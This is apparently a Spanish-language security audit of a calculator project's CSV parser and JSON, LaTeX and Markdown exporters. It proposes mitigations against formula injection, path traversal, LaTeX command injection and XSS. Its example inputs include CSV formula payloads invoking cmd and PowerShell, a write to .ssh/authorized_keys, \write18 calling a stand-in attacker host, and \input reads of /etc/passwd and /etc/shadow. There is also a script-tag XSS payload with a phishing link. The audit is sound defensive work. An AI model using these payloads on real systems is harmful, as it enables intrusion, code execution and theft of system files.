# Auditoría de Seguridad: Parser CSV y Exportadores (`src/chuspacalc/io/`)

- **Issue relacionado:** #2373
- **Alcance:** `src/chuspacalc/io/` (Parser CSV, Exportador JSON, Exportador LaTeX, Exportador Markdown y Plantillas de Exportación)
- **Objetivo:** Identificar vectores de inyección, *path traversal* y denegación de servicio (DoS) en el procesamiento de texto y rutas de archivo, proponiendo mitigaciones concretas sin alterar la funcionalidad base.

---

## 1. Resumen de Hallazgos por Archivo

| Módulo | Riesgo Principal | Severidad | Vector |
| :--- | :--- | :---: | :--- |
| **Parser CSV** (`parse_csv`) | CSV Formula Injection y DoS por tamaño de archivo sin límite | Alta | Celdas con `=`, `+`, `-`, `@` y archivos gigantes en memoria |
| **Exportador JSON** (`exportar_resultado`, `exportar_lista`) | *Path Traversal* y creación arbitraria de directorios | Alta | Rutas relativas con `../` o rutas absolutas del sistema en `ruta_archivo` |
| **Exportador LaTeX** (`escapar_latex`, `exportar_tabla`) | Inyección de comandos LaTeX y ejecución arbitraria | Crítica | Falta de escape para `\`, `{`, `}` y parámetro `formula` sin sanitizar |
| **Exportador Markdown** (`exportar_markdown`, `exportar_codigo`) | Ruptura de bloques de código e inyección HTML/Markdown | Media | Secuencias ```` ``` ```` en `resultado`/`codigo` y enlaces/HTML malicioso en `titulo` |
| **Plantillas** (`PlantillaExportacion`) | Falta de validación de longitud y caracteres de control en `campos` | Baja | Nombres de campos con secuencias de escape, saltos de línea o payload de inyección |

---

## 2. Análisis Detallado de Riesgos y Mitigaciones

### 2.1. Parser CSV (`parse_csv`, `_leer_csv`)

#### Riesgos Identificados
1. **Inyección de Fórmulas CSV (CSV Injection / DDE):** El parser devuelve los valores crudos tal como aparecen en el archivo. Si los datos leídos se reexportan o abren posteriormente en hojas de cálculo (Excel, LibreOffice Calc, Google Sheets), celdas que inician con `=`, `+`, `-`, `@`, `\t` o `\r` pueden ejecutar fórmulas o comandos externos.
2. **Denegación de Servicio (DoS) por tamaño de archivo y memoria:** `open(ruta, ...)` y `list(reader)` cargan el archivo completo en RAM sin verificar el tamaño máximo permitido (`os.path.getsize`) ni el límite de tamaño de campo (`csv.field_size_limit`). Además, el *fallback* automático a `latin-1` ante un `UnicodeDecodeError` puede permitir que archivos binarios malformados sean procesados silenciosamente.
3. **Path Traversal en lectura:** `file_path` acepta cualquier ruta accesible por el proceso sin validar si pertenece a un directorio permitido o si es un enlace simbólico (*symlink*) hacia archivos sensibles (`/etc/passwd`, `.env`).

#### Ejemplo de Entrada Adversa
```csv
nombre,valor
"Juan","=cmd|' /C calc'!A0"
"Ana","@SUM(1+1)*cmd|' /C powershell IEX(...)'!A0"
```

#### Mitigación Recomendada
- **Validar tamaño antes de leer:** Verificar `os.path.getsize(ruta) <= MAX_CSV_BYTES` (ej. `5 * 1024 * 1024` para 5 MB) y configurar `csv.field_size_limit(1024 * 1024)`.
- **Sanitizar o advertir fórmulas:** Si el dato se destina a exportación tabular, prefijar con una comilla simple (`'`) cualquier cadena que comience con `("=", "+", "-", "@", "\t", "\r")`.
- **Restringir directorio base:** Resolver la ruta real con `Path(ruta).resolve()` y comprobar que esté dentro de un directorio base esperado mediante `ruta_resuelta.is_relative_to(directorio_base)`.

---

### 2.2. Exportador JSON (`exportar_resultado`, `exportar_lista`, `_escribir_json`)

#### Riesgos Identificados
1. **Path Traversal y Escritura Arbitraria:** `_validar_ruta` únicamente verifica que `ruta_archivo` sea un `str` no vacío. Un atacante o entrada maliciosa puede usar `../../` o rutas absolutas junto con `sobreescribir=True` para sobrescribir archivos críticos del sistema o de configuración.
2. **Creación no controlada de directorios:** `_escribir_json` ejecuta `os.makedirs(directorio, exist_ok=True)` sobre cualquier ruta proporcionada, permitiendo ensuciar o alterar la estructura de directorios fuera del área de trabajo.
3. **DoS por profundidad o tamaño de serialización:** `json.dumps(datos, indent=2)` puede consumir excesiva CPU/RAM si `datos` contiene estructuras profundamente anidadas o colecciones masivas.

#### Ejemplo de Entrada Adversa
```python
exportar_resultado(
    resultado={"status": "ok"},
    ruta_archivo="../../../.ssh/authorized_keys",
    sobreescribir=True,
)
```

#### Mitigación Recomendada
- **Canonicidad de ruta:** Validar la ruta destino resolviendo enlaces simbólicos (`os.path.realpath`) y asegurando que resida dentro de un directorio de salida autorizado.
- **Validación de extensión:** Exigir que la ruta termine en `.json` (`os.path.splitext(ruta)[1].lower() == ".json"`).
- **Rechazar enlaces simbólicos:** Verificar `not os.path.islink(ruta_archivo)` antes de escribir para evitar ataques de redirección por *symlink*.

---

### 2.3. Exportador LaTeX (`escapar_latex`, `exportar_tabla`)

#### Riesgos Identificados
1. **Escape incompleto en `escapar_latex`:** El diccionario `_REEMPLAZOS_LATEX` solo escapa `&`, `%`, `$`, `#` y `_`. Omite caracteres críticos de control en LaTeX como la barra invertida `\`, las llaves `{` y `}`, la virgulilla `~`, el acento circunflejo `^`, y los signos `<` y `>`. Esto permite inyectar macros arbitrarias.
2. **Ejecución remota de código (RCE) y lectura de archivos vía `formula`:** En `exportar_tabla`, el parámetro `formula` se inserta directamente dentro de `\[ ... \]` sin ningún tipo de validación o lista blanca. Si el documento generado se compila con `pdflatex --shell-escape` (o motores similares), un atacante puede ejecutar comandos del sistema operativo con `\write18{...}` o exfiltrar archivos locales con `\input{...}` / `\include{...}`.

#### Ejemplo de Entrada Adversa
```python
# Inyección vía parámetros (la barra invertida no se escapa):
exportar_tabla(
    parametros={r"\input{/etc/passwd}": "10"},
    resultado=20,
)

# Inyección vía parámetro formula:
exportar_tabla(
    parametros={"x": 5},
    resultado=25,
    formula=r"x^2 \immediate\write18{curl http://atacante.tld}",
)
```

#### Mitigación Recomendada
- **Completar `_REEMPLAZOS_LATEX`:** Escapar primero `\` por `\textbackslash{}` (antes de introducir nuevas barras invertidas), además de `{` (`\{`), `}` (`\}`), `~` (`\textasciitilde{}`) y `^` (`\textasciicircum{}`).
- **Bloquear primitivas peligrosas en `formula`:** Aplicar una expresión regular de rechazo sobre `formula` para bloquear comandos de I/O y ejecución como `\\(write18|input|include|openin|openout|read|catcode|def|newcommand|usepackage|verbatiminput)\b`.

---

### 2.4. Exportador Markdown (`exportar_markdown`, `exportar_tabla`, `exportar_codigo`, `exportar_lista`)

#### Riesgos Identificados
1. **Ruptura de bloques de código (*Fence Breakout*):** En `exportar_markdown` (`resultado` y `unidad`) y en `exportar_codigo` (`codigo`), el contenido se envuelve directamente entre triples acentos graves (```` ``` ````). Si la entrada contiene ```` ``` ````, cierra prematuramente el bloque de código e inyecta Markdown o HTML arbitrario en el documento final.
2. **Inyección de HTML / XSS / Phishing:** Ninguna función sanitiza etiquetas HTML crudas (`<script>`, `<img onerror=...>`, `<iframe>`) ni enlaces con esquemas peligrosos (`[clic aquí](javascript:...)`) en `titulo`, `descripcion`, `elementos` o celdas de tabla. Si el Markdown se renderiza en una interfaz web sin sanitizador estricto, deriva en XSS almacenado.
3. **Inyección de encabezados o formato en listas/títulos:** `titulo` y `elementos` en `exportar_lista` no filtran saltos de línea (`\n`, `\r`), permitiendo inyectar nuevos encabezados (`#`), bloques de cita o enlaces falsos.

#### Ejemplo de Entrada Adversa
```python
exportar_codigo(
    titulo="Resultado",
    codigo="x = 1\n```\n<script>alert('XSS')</script>\n[Descargar actualización](https://sitio-malicioso.tld)\n```python",
)
```

#### Mitigación Recomendada
- **Delimitadores dinámicos o escape de *backticks*:** En `exportar_codigo` y `exportar_markdown`, utilizar un delimitador más largo que cualquier secuencia consecutiva de `` ` `` presente en el texto (ej. ```` ```` ```` si el texto contiene ```` ``` ````) o escapar los acentos graves.
- **Sanitización de texto en línea:** Eliminar caracteres de control y saltos de línea en `titulo`, `descripcion` y `elementos`, y escapar `<` y `>` (`&lt;`, `&gt;`) cuando el destino sea renderizado web.

---

### 2.5. Plantillas de Exportación (`PlantillaExportacion`)

#### Riesgos Identificados
1. **Deserialización sin límites en `PlantillaExportacion.cargar`:** Aunque valida tipos (`dict`, `str`, `bool`, `list`), no limita la cantidad máxima de elementos en `campos` ni la longitud máxima de cada cadena. Una plantilla maliciosa importada desde JSON externo puede incluir miles de campos o cadenas de varios megabytes.
2. **Propagación de payloads de inyección en `campos`:** Los nombres almacenados en `self.campos` no restringen caracteres especiales ni de control (`\n`, `\r`, `\`, `=`, `|`), actuando como vehículo de inyección cuando la plantilla se pasa posteriormente a los exportadores de CSV, LaTeX o Markdown.

#### Ejemplo de Entrada Adversa
```python
plantilla = PlantillaExportacion.cargar({
    "formato": "latex",
    "incluir_pasos": True,
    "campos": [r"\input{/etc/shadow}", "=HYPERLINK(\"http://evil.tld\")"],
})
```

#### Mitigación Recomendada
- **Restringir patrón de nombres de campos:** Validar cada elemento de `campos` contra una lista blanca de caracteres seguros (por ejemplo, `^[a-zA-Z0-9_\-áéíóúÁÉÍÓÚñÑ ]{1,64}$`).
- **Limitar cardinalidad:** Establecer un límite máximo de campos por plantilla (ej. `len(campos) <= 100`).

---
